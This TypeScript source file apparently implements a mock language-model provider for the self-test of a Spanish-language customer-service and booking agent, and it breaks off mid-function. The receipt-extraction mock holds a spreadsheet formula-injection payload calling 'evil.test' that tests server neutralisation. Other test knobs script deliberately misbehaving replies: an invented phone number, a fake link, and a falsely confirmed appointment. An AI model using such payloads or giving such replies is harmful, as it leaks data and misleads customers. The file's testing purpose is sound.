import {
  FOLLOW_UP_SECTION_MARKER,
  JUDGE_MARKER,
  TEAM_RESUME_MARKER,
  TRANSACTIONAL_MARKER,
} from "@/server/ai/prompts";
import { FOLLOW_UP_MARKER } from "@/server/ai/follow-up";
import { TRAINER_MARKER } from "@/server/ai/trainer-prompts";
import { CLOCK_MARKER } from "@/lib/agent-clock";
import {
  LISTINGS_MARKER,
  MCP_MARKER,
  PERSONAL_NUMBER_MARKER,
  STAYS_MARKER,
} from "@/server/mcp/markers";
import { ATTACHMENT_MARKER } from "@/lib/inbound-media";
import { REPLY_NOW_NOTICE, STICKER_DESCRIBE_MARKER, SYSTEM_NOTICE_PREFIX, TRAINER_IMAGE_READ_MARKER } from "@/lib/ai";
import { TRAINER_IMAGE_MARKER } from "@/lib/trainer-image";
import { DYNAMIC_TOOLS_HEADING } from "@/server/mcp/dynamic-tools";
import { RECEIPT_CONFIRM_MARKER, RECEIPT_EXTRACT_MARKER } from "@/lib/ai/receipt";

/**
 * Proveedor LLM determinista para el self-test (contrato mocks.md).
 * Despacha por contenido del último mensaje `user` (o del system si es el
 * juez). JAMÁS es fallback en runtime: solo responde si OPENROUTER_BASE_URL
 * apunta explícitamente a él y el gate de mocks está activo.
 */

/** 015: el contenido puede venir en partes (texto + input_audio). */
type InContent =
  | string
  | {
      type: string;
      text?: string;
      input_audio?: { data: string; format: string };
      image_url?: { url: string };
      /** 027: PDF. */
      file?: { filename?: string; file_data?: string };
      /** 039: video. */
      video_url?: { url: string };
    }[];
type InMessage = { role: string; content: InContent };

/** Transcripción fija que devuelve el mock ante cualquier `input_audio`. */
export const MOCK_TRANSCRIPTION =
  "Cuando pregunten por precio de mensura decí que arranca en ciento cincuenta mil pesos";

/** 020: transcripción fija de una nota de voz de un CLIENTE (no del dueño). */
export const MOCK_INBOUND_TRANSCRIPTION =
  "Hola, quería saber si tenés algo disponible para cuatro personas el fin de semana que viene";

/** 020: descripción fija que devuelve el mock ante cualquier `image_url`. */
export const MOCK_IMAGE_SUMMARY = "un comprobante de transferencia bancaria";

/** 039: lo que «se ve» en cualquier video MP4 del self-test. */
export const MOCK_VIDEO_SUMMARY =
  "una pérdida de agua debajo de la bacha de la cocina: gotea el sifón y el mueble está mojado";

/** 038: lo que «expresa» cualquier sticker WebP del self-test. */
export const MOCK_STICKER_SUMMARY = "un pulgar arriba";

/** 027: resumen fijo de un PDF del cliente (sin datos sensibles). */
export const MOCK_DOCUMENT_SUMMARY =
  "una lista de requisitos para alquilar: pide recibo de sueldo, garantía y documentación de los inquilinos para ingresar el 1 de noviembre.";

/** 022: lectura fija de una imagen que el DUEÑO le manda a su agente. */
export const MOCK_TRAINER_IMAGE_READING =
  "LISTA DE PRECIOS 2026\nMensura: precio desde $150.000\nRelevamiento con dron: $90.000 por hectárea\nSeña: 30% al confirmar\n\nEs la foto de una lista de precios impresa del negocio.";

function textOf(c: InContent | undefined): string {
  if (!c) return "";
  if (typeof c === "string") return c;
  return c
    .filter((p) => p.type === "text")
    .map((p) => p.text ?? "")
    .join("\n");
}

function hasAudio(c: InContent | undefined): boolean {
  return Array.isArray(c) && c.some((p) => p.type === "input_audio");
}

function hasImage(c: InContent | undefined): boolean {
  return Array.isArray(c) && c.some((p) => p.type === "image_url");
}

function hasVideo(c: InContent | undefined): boolean {
  return Array.isArray(c) && c.some((p) => p.type === "video_url");
}

function hasFile(c: InContent | undefined): boolean {
  return Array.isArray(c) && c.some((p) => p.type === "file");
}

/** 034: texto plano del archivo adjunto (el wa-mock deja marcas al final). */
function attachmentText(c: InContent | undefined): string {
  if (!Array.isArray(c)) return "";
  const part = c.find((p) => p.type === "image_url" || p.type === "file");
  const uri = part?.image_url?.url ?? part?.file?.file_data ?? "";
  const b64 = uri.split(",")[1] ?? "";
  const name = part?.file?.filename ?? "";
  return `${Buffer.from(b64, "base64").toString("latin1")} ${name}`.toLowerCase();
}

/** 034: descripción de una foto que NO es un comprobante. */
export const MOCK_PHOTO_SUMMARY = "una foto de la pileta de una cabaña";

/**
 * 034: lectura completa de un comprobante para la planilla. Marcas en el
 * archivo: `notreceipt` → no es comprobante; `op123` → ese n° de operación
 * (si no, uno fijo: dos envíos iguales = repetido); `inject` → un titular
 * con fórmula (el servidor tiene que neutralizarla).
 */
function mockReceiptExtraction(system: string, file: string): string {
  if (/notreceipt/.test(file)) return JSON.stringify({ is_receipt: false, values: {} });
  const op = /op(\d+)/.exec(file)?.[1] ?? "000123456789";
  const columns = (system.split("COLUMNAS:\n")[1] ?? "")
    .split("\n\n")[0]!
    .split("\n")
    .map((l) => l.replace(/^- /, "").trim())
    .filter(Boolean);
  const known: Record<string, string> = {
    fecha: "07/10/2026",
    "fecha de la transferencia": "07/10/2026",
    importe: "80000",
    moneda: "ARS",
    banco: "Banco Galicia",
    "banco o billetera de origen": "Banco Galicia",
    "titular de origen": /inject/.test(file) ? '=IMPORTXML("http://evil.test","//a")' : "Juan Pérez",
    "cuit/cuil de origen": "20-12345678-9",
    "cuenta de destino": "alias NEGOCIO.CABANAS",
    "n° de operación": op,
    operación: op,
    concepto: /concepto: ([^\n]+)/i.exec(system)?.[1]?.trim() ?? "Seña",
  };
  const values: Record<string, string | null> = {};
  for (const c of columns) values[c] = known[c.toLowerCase()] ?? null;
  return JSON.stringify({ is_receipt: true, values, operation_id: op, amount: "80000" });
}

/** Lo que contesta Claude a un pedido que termina en un mensaje del agente. */
export const MOCK_PREFILL_CONTINUATION = "\n\nMientras tanto, ¿hay algo más en lo que te pueda ayudar?";

/**
 * Los avisos del CRM viajan como `user` con `SYSTEM_NOTICE_PREFIX` (ver
 * `endWithReplyTurn`); las perillas del mock los esperan como `system`.
 */
function fromNotices(messages: InMessage[]): InMessage[] {
  const out: InMessage[] = [];
  for (const m of messages) {
    const text = m.role === "user" ? textOf(m.content) : "";
    if (text.startsWith(SYSTEM_NOTICE_PREFIX)) {
      if (text === REPLY_NOW_NOTICE) continue;
      out.push({ ...m, role: "system", content: text.slice(SYSTEM_NOTICE_PREFIX.length).trimStart() });
    } else {
      out.push(m);
    }
  }
  return out;
}

export function aiMockCompletion(rawMessages: InMessage[]): string {
  // Como Claude: un pedido que termina en un mensaje del agente (los avisos
  // de sistema no cuentan: Anthropic los saca a `system`) se CONTINÚA en vez
  // de contestar el JSON. Así el E2E ve si algún camino vuelve a mandarlo.
  const lastTurn = [...rawMessages].reverse().find((m) => m.role !== "system");
  if (lastTurn?.role === "assistant") return MOCK_PREFILL_CONTINUATION;
  const messages = fromNotices(rawMessages);
  const system = textOf(messages.find((m) => m.role === "system")?.content);
  // 042: el turno que redacta un seguimiento.
  if (system.startsWith(FOLLOW_UP_MARKER)) return dispatchFollowUp(messages, system);
  const raw = aiMockCompletionCore(messages);
  return system.includes(FOLLOW_UP_SECTION_MARKER) ? withFollowUpMarks(messages, raw) : raw;
}

/**
 * 042: perillas del seguimiento. El último mensaje del CLIENTE manda:
 * «[E2E_SEG_NADA]» → el modelo decide no mandar el recordatorio;
 * «[E2E_SEG_ROTO]» → JSON inválido (no sale nada: línea «no lo pudo redactar»);
 * «[E2E_SEG_PRECIO]» → el texto trae un importe (la guarda → respaldo).
 */
function dispatchFollowUp(messages: InMessage[], system: string): string {
  const client = messages
    .filter((m) => m.role === "user")
    .map((m) => textOf(m.content))
    .join("\n");
  const step = /seguimiento 2 de 2/.test(system) ? 2 : 1;
  if (client.includes("[E2E_SEG_NADA]")) {
    return JSON.stringify({ action: "none", reason: "el cliente ya resolvió su consulta" });
  }
  if (client.includes("[E2E_SEG_ROTO]")) return "esto no es JSON";
  if (client.includes("[E2E_SEG_PRECIO]")) {
    return JSON.stringify({ action: "reply", text: "¡Hola! Te recuerdo que la cabaña sale $85.000 la noche." });
  }
  const name = /Saludalo por su nombre: ([^.]+)\./.exec(system)?.[1];
  return JSON.stringify({
    action: "reply",
    text:
      step === 1
        ? `¡Hola${name ? `, ${name}` : ""}! ¿Pudiste ver lo que te pasé? (recordatorio 1 de la IA)`
        : `¡Hola${name ? `, ${name}` : ""}! Te dejo el contacto por si más adelante querés consultar (recordatorio 2 de la IA)`,
  });
}

/**
 * 042: con el seguimiento encendido, el modelo marca cada respuesta. Por
 * defecto «espera respuesta»; «[E2E_CIERRE]» → no espera; «[E2E_SIN_MARCA]»
 * → sin marca; «[E2E_NO_INTERESA]» → se despide y da de baja.
 */
function withFollowUpMarks(messages: InMessage[], raw: string): string {
  const lastClient = [...messages]
    .reverse()
    .find((m) => m.role === "user" && !textOf(m.content).startsWith("[HERRAMIENTA]"));
  const said = textOf(lastClient?.content);
  let parsed: Record<string, unknown>;
  try {
    parsed = JSON.parse(raw) as Record<string, unknown>;
  } catch {
    return raw;
  }
  if (said.includes("[E2E_NO_INTERESA]")) {
    return JSON.stringify({
      action: "reply",
      text: "¡Entendido! No te escribo más. Cualquier cosa, acá estoy.",
      awaiting_reply: false,
      opt_out: true,
    });
  }
  if (!["reply", "update_lead", "move_stage"].includes(String(parsed.action))) return raw;
  if (said.includes("[E2E_SIN_MARCA]")) return raw;
  return JSON.stringify({ ...parsed, awaiting_reply: !said.includes("[E2E_CIERRE]") });
}

function aiMockCompletionCore(messages: InMessage[]): string {
  const lastUserMsg = [...messages].reverse().find((m) => m.role === "user");
  // 034: lectura completa del comprobante (antes que imagen/PDF: también trae archivo).
  const sys0 = textOf(messages.find((m) => m.role === "system")?.content);
  // 049/CRM-6: segunda lectura; un archivo con «notreceipt» no es comprobante.
  if (sys0.includes(RECEIPT_CONFIRM_MARKER)) {
    return JSON.stringify({ is_receipt: !/notreceipt/.test(attachmentText(lastUserMsg?.content)) });
  }
  if (sys0.includes(RECEIPT_EXTRACT_MARKER)) {
    return mockReceiptExtraction(sys0, attachmentText(lastUserMsg?.content));
  }
  // 015: nota de voz → transcripción en texto plano (no JSON). Un `format`
  // flac dispara el sentinel de "sin contenido" para el camino infeliz.
  if (lastUserMsg && hasAudio(lastUserMsg.content)) {
    const parts = lastUserMsg.content as Exclude<InContent, string>;
    const audio = parts.find((p) => p.type === "input_audio")?.input_audio;
    if (audio?.format === "flac") return "[SIN_CONTENIDO]";
    // 020: el audio de un cliente (ogg, el formato de WhatsApp) trae una
    // consulta de alojamiento; el del entrenador (m4a/wav) enseña al agente.
    return audio?.format === "ogg" ? MOCK_INBOUND_TRANSCRIPTION : MOCK_TRANSCRIPTION;
  }

  // 039: video → resumen (texto plano). El wa-mock deja el id al final del
  // MP4: uno con «empty» dispara el sentinel para el camino infeliz.
  if (lastUserMsg && hasVideo(lastUserMsg.content)) {
    const parts = lastUserMsg.content as Exclude<InContent, string>;
    const uri = parts.find((p) => p.type === "video_url")?.video_url?.url ?? "";
    const raw = Buffer.from(uri.split(",")[1] ?? "", "base64").toString("latin1");
    return /empty/.test(raw) ? "[SIN_CONTENIDO]" : MOCK_VIDEO_SUMMARY;
  }

  // 027: PDF → resumen (texto plano). Un nombre con «ilegible» dispara el
  // sentinel para el camino infeliz.
  if (lastUserMsg && hasFile(lastUserMsg.content)) {
    const parts = lastUserMsg.content as Exclude<InContent, string>;
    const file = parts.find((p) => p.type === "file")?.file;
    if (/ilegible/i.test(file?.filename ?? "")) return "[SIN_CONTENIDO]";
    // 034: un PDF llamado «comprobante…» es un comprobante de transferencia.
    if (/comprobante/i.test(file?.filename ?? "")) return "un comprobante de transferencia bancaria en PDF.";
    return MOCK_DOCUMENT_SUMMARY;
  }

  // 020: imagen → descripción en una línea (texto plano, no JSON). Un PNG
  // dispara el sentinel de "no se entiende" para el camino infeliz.
  if (lastUserMsg && hasImage(lastUserMsg.content)) {
    const parts = lastUserMsg.content as Exclude<InContent, string>;
    const url = parts.find((p) => p.type === "image_url")?.image_url?.url ?? "";
    if (url.startsWith("data:image/png")) return "[SIN_CONTENIDO]";
    // 038: un sticker se describe por lo que expresa.
    if (textOf(messages.find((m) => m.role === "system")?.content).includes(STICKER_DESCRIBE_MARKER)) {
      return MOCK_STICKER_SUMMARY;
    }
    // 022: la imagen del dueño en el Entrenador se LEE completa (precios
    // incluidos); la del cliente (020) se describe en una línea.
    const sys = textOf(messages.find((m) => m.role === "system")?.content);
    if (sys.includes(TRAINER_IMAGE_READ_MARKER)) return MOCK_TRAINER_IMAGE_READING;
    if (/photo/.test(attachmentText(lastUserMsg.content))) return MOCK_PHOTO_SUMMARY;
    return MOCK_IMAGE_SUMMARY;
  }

  const system = textOf(messages.find((m) => m.role === "system")?.content);
  const lastUser = textOf(lastUserMsg?.content);

  // 015: entrenador — el dueño enseña, el mock traduce a cambios.
  if (system.includes(TRAINER_MARKER)) return dispatchTrainer(system, lastUser);

  // Juez del Laboratorio: veredicto determinista por persona. Para cerrar el
  // loop del self-test, la persona fuera_de_kb pasa a verde si el CONOCIMIENTO
  // configurado ya cubre garantías/devoluciones (sugerencia aplicada).
  if (system.includes(JUDGE_MARKER)) {
    const kbSection =
      lastUser
        .split("CONOCIMIENTO CONFIGURADO:")[1]
        ?.split("TRANSCRIPT COMPLETO:")[0] ?? "";
    const kbCoversWarranty = /garant|devoluc/i.test(kbSection);
    if (lastUser.includes("fuera_de_kb") && !kbCoversWarranty) {
      return JSON.stringify({
        veredicto: "rojo",
        hallazgos: [
          {
            tipo: "fuera_de_kb",
            evidencia:
              "El cliente preguntó por garantías y devoluciones y el conocimiento no lo cubre.",
            sugerencia: {
              pregunta: "¿Cuál es la política de garantías y devoluciones?",
              respuesta:
                "Aceptamos devoluciones dentro de los 30 días con ticket de compra; la garantía depende del fabricante.",
            },
          },
        ],
      });
    }
    return JSON.stringify({ veredicto: "verde", hallazgos: [] });
  }

  const text = lastUser.toLowerCase();

  // 038: el caso real del 🙀 — el modelo contesta texto suelto (no JSON). En
  // el reintento, con el aviso viejo (solo, sin su respuesta) elegía callar
  // «porque la respuesta anterior no fue JSON»; con el aviso nuevo (ve lo
  // que contestó y que es solo de formato) lo convierte en `reply`.
  // 038: un modelo terco que SIEMPRE calla por el formato en el reintento.
  if (lastUser.trim() === "😿") {
    const strict = messages.some((m) => m.role === "system" && textOf(m.content).startsWith("STRICT"));
    return strict
      ? JSON.stringify({ action: "none", reason: "previous response was not valid JSON" })
      : "😿 ¿Qué pasó?";
  }
  if (lastUser.trim() === "🙀") {
    const strict = messages.filter((m) => m.role === "system").map((m) => textOf(m.content)).find((t) => t.startsWith("STRICT"));
    if (!strict) return "😅 ¡Uy! ¿Te asustó algo? Contame y lo vemos.";
    const previous = [...messages].reverse().find((m) => m.role === "assistant");
    if (strict.includes("SOLO sobre el formato") && previous) {
      return JSON.stringify({ action: "reply", text: textOf(previous.content) });
    }
    return JSON.stringify({ action: "none", reason: "previous response was not valid JSON" });
  }

  // 032: herramientas genéricas del conector (flujo de reserva). Solo con la
  // sección en el prompt y con disparadores concretos; si no, sigue de largo.
  const genericTurn = dispatchGenericTools(messages, system, lastUser);
  if (genericTurn) return genericTurn;

  // 034: planillas de consulta. Responde con la fila que coincide con TODAS
  // las palabras de la pregunta; si la planilla vino recortada y no está,
  // pide `search_sheet`; con el resultado, contesta con la primera fila.
  const sheetTurn = dispatchSheets(system, lastUser);
  if (sheetTurn) return sheetTurn;

  // 020: adjunto del cliente. Va PRIMERO entre las ramas del agente: sin
  // esto el self-test no puede distinguir «el agente vio la foto» de «el
  // agente respondió cualquier cosa», que es justo lo que hay que probar.
  if (lastUser.includes(ATTACHMENT_MARKER)) {
    // 030: historias de Instagram — la respuesta prueba que el agente supo
    // qué pasó y qué se veía.
    if (/respondi[oó] a una de tus historias/i.test(lastUser)) {
      const seen = /se ve[ií]a: ([^\n]+)/.exec(lastUser)?.[1]?.trim();
      return JSON.stringify({
        action: "reply",
        text: `¡Gracias por responder la historia!${seen ? ` (vi: ${seen.slice(0, 60)})` : ""}`,
      });
    }
    // 039: el agente responde según lo que se ve en el video; sin verlo,
    // sigue con lo demás (no dice «no puedo abrir el video»).
    const video = /mandó un video: ([^\n]+)/.exec(lastUser);
    if (video) {
      return JSON.stringify({
        action: "reply",
        text: `Gracias por el video. Por lo que se ve (${video[1]!.trim().slice(0, 80)}), te mandamos a alguien a revisarlo. ¿En qué zona estás?`,
      });
    }
    if (/mandó un video que no viste/i.test(lastUser)) {
      return JSON.stringify({ action: "reply", text: "¡Gracias! Contame en una frase qué muestra así te ayudo." });
    }
    // 038: el sticker se toma como un gesto (con lo que expresa, si se vio).
    if (/mandó un sticker/i.test(lastUser)) {
      const seen = /como un emoji grande\): ([^\n]+?)\. Tomalo/.exec(lastUser)?.[1]?.trim();
      return JSON.stringify({
        action: "reply",
        text: seen ? `¡Buenísimo! 😊 (entendí tu sticker: ${seen})` : "¡Buenísimo! 😊",
      });
    }
    if (/te mencion[oó] en una historia/i.test(lastUser)) {
      return JSON.stringify({ action: "reply", text: "¡Gracias por mencionarnos en tu historia! 💛" });
    }
    if (/comprobante|transferencia|pago/i.test(lastUser)) {
      // Redactado a propósito para NO prometer una reserva: la guarda de 016
      // reemplaza «te confirmamos la reserva», y hace bien — el negocio no
      // confirma nada hasta que el alojamiento verifica el pago.
      return JSON.stringify({
        action: "reply",
        text:
          "Recibí el comprobante, gracias. Una vez que verifiquemos que el pago ingresó, " +
          "te enviamos la confirmación por correo.",
      });
    }
    if (/no se pudo transcribir/i.test(lastUser)) {
      return JSON.stringify({
        action: "reply",
        text: "Perdón, no pude escuchar el audio. ¿Me lo escribís así te ayudo?",
      });
    }
    // 027: el agente usa el resumen del PDF (el tipo de documento sale del
    // propio contexto: así el guion prueba que lo vio).
    const pdf = /documento PDF: ([^:.\n]+)/.exec(lastUser);
    if (pdf) {
      return JSON.stringify({
        action: "reply",
        text: `Leí el documento que mandaste (${pdf[1]!.trim()}). ¿Querés que coordinemos una visita?`,
      });
    }
    if (/documento que no se pudo leer/i.test(lastUser)) {
      return JSON.stringify({
        action: "reply",
        text: "No pude abrir el documento. ¿Me contás de qué se trata?",
      });
    }
    if (/no se pudo ver/i.test(lastUser)) {
      return JSON.stringify({
        action: "reply",
        text: "No pude abrir la imagen. ¿Me contás de qué se trata?",
      });
    }
    return JSON.stringify({
      action: "reply",
      text: "Recibí lo que me mandaste. ¿Me contás de qué se trata así te ayudo?",
    });
  }

  // 025 (US3): lo que haría un modelo que respeta las reglas de privacidad.
  // Va antes del resto: la persona «datos_ajenos» mezcla palabras que otras
  // ramas tomarían («teléfono», «urgente»).
  // Solo sobre mensajes del CLIENTE: un resultado de herramienta no es algo
  // que alguien haya preguntado.
  const fromClient = !lastUser.startsWith("[HERRAMIENTA]");
  const privacy = fromClient ? dispatchPrivacy(lastUser) : null;
  if (privacy) return privacy;

  // 025 (AC3.3): perilla del guion E2E — un modelo que INVENTA un teléfono
  // ajeno. La guarda del pipeline tiene que sacarlo antes de enviar.
  if (lastUser.includes("[E2E_FILTRAR_TELEFONO]")) {
    return JSON.stringify({
      action: "reply",
      text: "Claro, te ayudo. Llamala a Marta al 351 555-1234, ella tiene las llaves.",
    });
  }

  // 041: «[E2E_KB] <palabra>» → responde con la línea del CONOCIMIENTO DEL
  // NEGOCIO del prompt que contiene la palabra (prueba que el turno ya ve
  // lo que Claude le enseñó). Sin coincidencia: «no lo sé».
  const kbProbe = /\[E2E_KB\]\s*(\S+)/.exec(lastUser);
  if (kbProbe) {
    const fold = (t: string) => t.normalize("NFD").replace(/\p{M}/gu, "").toLowerCase();
    const word = fold(kbProbe[1]!);
    const kbStart = system.indexOf("CONOCIMIENTO DEL NEGOCIO");
    const lines = kbStart >= 0 ? system.slice(kbStart).split("\n").slice(1) : [];
    const at = lines.findIndex((l) => fold(l).includes(word));
    // Si cae en la pregunta de una P/R («P: …»), la respuesta es la línea siguiente.
    const hit = at >= 0 && lines[at]!.startsWith("P:") && lines[at + 1]?.startsWith("R:") ? lines[at + 1] : lines[at];
    return JSON.stringify({
      action: "reply",
      text: hit ? hit.trim().slice(0, 300) : "Eso no lo sé todavía; lo consulto con el equipo.",
    });
  }

  // «[E2E_MONTOS]» → modelo que escribe los montos fijos del negocio y, además,
  // el precio de un departamento: la guarda deja los primeros y saca el segundo.
  if (lastUser.includes("[E2E_MONTOS]")) {
    return JSON.stringify({
      action: "reply",
      text: [
        "El servicio de ropa blanca cuesta 10.000 pesos por persona y se cobra por única vez, no por noche.",
        "La cochera con convenio cuesta 27.000 pesos por día.",
        "El transfer desde el aeropuerto es de 45.000 pesos y se le paga directo a la empresa.",
        "En una sola línea: ropa blanca $10.000, cochera $ 27.000 y transfer 45 mil pesos.",
        "El departamento te sale $300.000 por noche.",
      ].join("\n"),
    });
  }
  // 031: perillas del guion E2E del agente a la vista.
  // «[E2E_NADA]» → el modelo elige callar y dice por qué.
  if (lastUser.includes("[E2E_NADA]")) {
    return JSON.stringify({ action: "none", reason: "el cliente solo agradeció" });
  }
  // «[E2E_PROMESA]» → la promesa vacía del caso real: anota y anuncia una
  // búsqueda SIN buscar. Tras la corrección del pipeline, consulta de verdad
  // (con la nota en `lead_note`) o, sin conector, contesta sin prometer.
  // «[E2E_PROMESA_INSISTE]» → insiste aunque lo corrijan.
  if (lastUser.includes("[E2E_PROMESA")) {
    const tail = messages[messages.length - 1];
    const corrected = tail?.role === "system" && textOf(tail.content).includes("NO hay después");
    const note = "Consulta para 4 personas del 27 al 29 de noviembre.";
    if (!corrected || lastUser.includes("INSISTE")) {
      return JSON.stringify({
        action: "update_lead",
        note,
        reply: "Gracias. Busco opciones disponibles para 4 personas, del 27 al 29 de noviembre.",
      });
    }
    if (system.includes(MCP_MARKER)) {
      const [checkIn, checkOut] = [...lastUser.matchAll(/(\d{4}-\d{2}-\d{2})/g)].map((m) => m[1]);
      return JSON.stringify({
        action: "search_stays",
        check_in: checkIn,
        check_out: checkOut,
        guests: 4,
        lead_note: note,
      });
    }
    return JSON.stringify({ action: "reply", text: "Para esas fechas te cuento lo que tenemos: escribime qué tipo de lugar buscás." });
  }

  // Perillas del incidente del 14-oct-2026 (Altos de Calamuchita). Miran
  // TODO lo que escribió el cliente: dentro del tramo de herramientas el
  // último mensaje de usuario es el resultado, no el cliente.
  const clientSaid = messages
    .filter((m) => m.role === "user")
    .map((m) => textOf(m.content))
    .filter((t) => !t.startsWith("[HERRAMIENTA]"))
    .join("\n");
  // «[E2E_SIN_NOTA]» → `update_lead` con nombre y respuesta pero SIN nota
  // (el modelo real lo hizo tres veces seguidas).
  if (fromClient && clientSaid.includes("[E2E_SIN_NOTA]")) {
    return JSON.stringify({
      action: "update_lead",
      contact_name: "Alejandra",
      reply: "Perfecto, Alejandra. ¿Qué fecha de salida tenés pensada?",
    });
  }
  // «[E2E_SIN_LUGAR]» → el modelo real buscó para 6 y para 8 —vacías— y
  // quiso una más. Acá pide 11, 12, 13… (el mock entra hasta 10) mientras
  // no lo corrijan; corregido, contesta que no hay lugar.
  // «[E2E_SIN_LUGAR_TERCO]» → sigue pidiendo aunque lo corrijan.
  if (clientSaid.includes("[E2E_SIN_LUGAR") && system.includes(MCP_MARKER)) {
    const corrected = messages.some(
      (m) => m.role === "system" && textOf(m.content).includes("Ya no podés hacer más consultas al sistema de reservas")
    );
    if (!corrected || clientSaid.includes("TERCO")) {
      const [checkIn, checkOut] = [...clientSaid.matchAll(/(\d{4}-\d{2}-\d{2})/g)].map((m) => m[1]);
      const searched = messages.filter(
        (m) => m.role === "user" && textOf(m.content).startsWith("[HERRAMIENTA]")
      ).length;
      return JSON.stringify({
        action: "search_stays",
        check_in: checkIn,
        check_out: checkOut,
        guests: 11 + searched,
      });
    }
    return JSON.stringify({
      action: "reply",
      text: "Para esas fechas no me quedó lugar para 11, 12 ni 13 personas. ¿Querés que probemos otras fechas o dividir el grupo en dos casas?",
    });
  }

  // 025 (US4): número personal del dueño — un mensaje personal no se contesta.
  if (fromClient && system.includes(PERSONAL_NUMBER_MARKER) && isPersonalMessage(text)) {
    return JSON.stringify({ action: "none" });
  }

  // Persona pide_humano (el regex de respaldo captura la frase canónica; esta
  // rama cubre variantes que llegan al modelo).
  if (text.includes("humano") || text.includes("asesor")) {
    return JSON.stringify({ action: "handoff", reason: "cliente" });
  }

  // 014: tras una notificación por API, un modelo sensato calla si el
  // cliente no pregunta ni pide nada (sin `?` ni vocabulario de pedido).
  if (
    system.includes(TRANSACTIONAL_MARKER) &&
    !/[?¿]/.test(lastUser) &&
    !/\b(necesito|quiero|quisiera|puedo|podr[ií]a|c[oó]mo|cu[aá]ndo|d[oó]nde|problema|ayuda|no (puedo|encuentro|me)|cambiar|cancelar)\b/.test(text)
  ) {
    return JSON.stringify({ action: "none" });
  }

  // 036: retoma tras el equipo — un modelo sensato calla ante «lo pienso y te
  // aviso» y, si no, contesta lo pendiente sin presentarse. El E2E prueba así
  // que el turno recibió la sección de retoma.
  if (fromClient && system.includes(TEAM_RESUME_MARKER)) {
    if (/\b(lo (pienso|hablo|charlo|veo)|te aviso|cualquier cosa)\b/.test(text)) {
      return JSON.stringify({ action: "none", reason: "el cliente dijo que lo piensa y avisa" });
    }
    return JSON.stringify({
      action: "reply",
      text: `Perdón la demora. Retomo tu consulta: ${lastUser.slice(0, 80)}`,
    });
  }

  // 030: extras de Instagram y contexto de origen/comentario (E2E). Antes que
  // el conector: sus palabras («botones», «opciones», «¿de dónde vengo?»)
  // no son consultas de alojamiento.
  const igTurn = fromClient ? dispatchInstagram(messages, system, text) : null;
  if (igTurn) return igTurn;

  // 035: el mismo «¿de dónde vengo?» en WhatsApp — el E2E prueba así que el
  // turno recibió la sección ORIGEN del anuncio Click-to-WhatsApp.
  const waOriginTurn = fromClient ? dispatchWhatsAppOrigin(system, text) : null;
  if (waOriginTurn) return waOriginTurn;

  // «¿cómo me llamo?» → el E2E prueba que el turno recibió la sección
  // CONTACTO con el nombre del perfil (y saluda solo con el de pila).
  const nameTurn = fromClient ? dispatchContactName(system, text) : null;
  if (nameTurn) return nameTurn;

  // «¿qué hora es?» → el E2E prueba que el turno recibió la sección FECHA
  // Y HORA con la hora del negocio (y no la del servidor en UTC).
  const clockTurn = fromClient ? dispatchClock(system, text) : null;
  if (clockTurn) return clockTurn;

  // 044: perillas del E2E de etapas, antes que cualquier herramienta.
  // «[E2E_ETAPA:Perdido]» → respuesta con la etapa a bordo;
  // «[E2E_MOVER:Interesado]» → la acción vieja `move_stage`.
  const stageKnob = /\[e2e_(etapa|mover):([^\]]+)\]/.exec(text);
  if (stageKnob) {
    const stage = stageKnob[2]?.trim() ?? "";
    const reply = `¡Anotado! (${stage}, ${lastUser.length})`;
    return JSON.stringify(
      stageKnob[1] === "mover"
        ? { action: "move_stage", stage, reply }
        : { action: "reply", text: reply, stage }
    );
  }

  // «[E2E_AGENDE]» (con agenda) → el modelo desobedece «NO podés agendar» y
  // AFIRMA el turno en un reply: la guarda de turnos sin agendado lo tapa.
  // Antes que el conector y los calendarios para que gane el desempate.
  if (text.includes("[e2e_agende]") && system.includes("AGENDA DE TURNOS")) {
    return JSON.stringify({
      action: "reply",
      text: "¡Listo! Te agendé el turno para el martes a las 10. Te esperamos.",
    });
  }

  // Conector MCP (016): VA ANTES QUE LA AGENDA a propósito. El regex de
  // `mentionsCalendar` incluye "disponibilidad" y "reservar", así que una
  // empresa con agenda Y conector le ofrecería un turno de 30 minutos a
  // quien está preguntando por una cabaña. El orden es el desempate.
  const stayTurn = dispatchStays(messages, system);
  if (stayTurn) return stayTurn;

  // 051: calendarios de las unidades (iCal de Airbnb).
  const icalTurn = dispatchIcalStays(messages, system);
  if (icalTurn) return icalTurn;

  // Publicaciones de Mercado Libre (025): también antes que la agenda —
  // «visita» y «horario» no deben terminar en un turno de 30 minutos cuando
  // la empresa no tiene la agenda para visitas.
  const listingsTurn = dispatchListings(messages, system);
  if (listingsTurn) return listingsTurn;

  // Agenda de turnos (005, research D10): despacho determinista de las
  // acciones-herramienta. Solo si el prompt trae la sección de agenda.
  const calendarTurn = dispatchCalendar(messages, system, lastUser, text);
  if (calendarTurn) return calendarTurn;

  // Intención de compra → mover a Interesado.
  if (
    text.includes("lo compro") ||
    text.includes("quiero comprar") ||
    text.includes("me lo llevo")
  ) {
    return JSON.stringify({
      action: "move_stage",
      stage: "Interesado",
      reply: "¡Excelente! Te aparto el producto y un compañero te confirma el pago.",
    });
  }

  const eco = lastUser.slice(0, 80);
  return JSON.stringify({
    action: "reply",
    text: `Respuesta de prueba sobre: ${eco}`,
  });
}

/**
 * 030: ramas de Instagram. `botones` → un botón con un enlace del contexto y
 * otro INVENTADO (la guarda tiene que descartarlo); `opciones` → respuestas
 * rápidas (con «email»); `carrusel` → tarjetas con los enlaces del contexto;
 * «mi email es …» → contact_email; «¿de dónde vengo?» → el origen del prompt;
 * «¿qué comenté?» → la nota [COMENTARIO] del historial.
 */
function dispatchInstagram(messages: InMessage[], system: string, text: string): string | null {
  if (!system.includes("mensajes directos de Instagram")) return null;
  const corpus = messages.map((m) => textOf(m.content)).join("\n");
  const urls = [...new Set(corpus.match(/https:\/\/[^\s)»"'…]+/g) ?? [])]
    .map((u) => u.replace(/[.,;]$/, ""))
    .filter((u) => /^https:\/\/[a-z0-9-]+(\.[a-z0-9-]+)+\//i.test(`${u}/`));
  if (text.includes("botones")) {
    return JSON.stringify({
      action: "reply",
      text: "Te dejo los enlaces para que lo veas tranquilo.",
      buttons: [
        ...(urls[0] ? [{ title: "Ver la cabaña", url: urls[0] }] : []),
        { title: "Inventado", url: "https://inventado.example/reservar" },
      ],
    });
  }
  if (text.includes("opciones")) {
    return JSON.stringify({
      action: "reply",
      text: "¿Querés que te pase fechas o preferís dejarme tu email?",
      quick_replies: ["Ver fechas", "Hablar por WhatsApp", "email"],
    });
  }
  if (text.includes("carrusel")) {
    return JSON.stringify({
      action: "reply",
      text: "Estas son las opciones:",
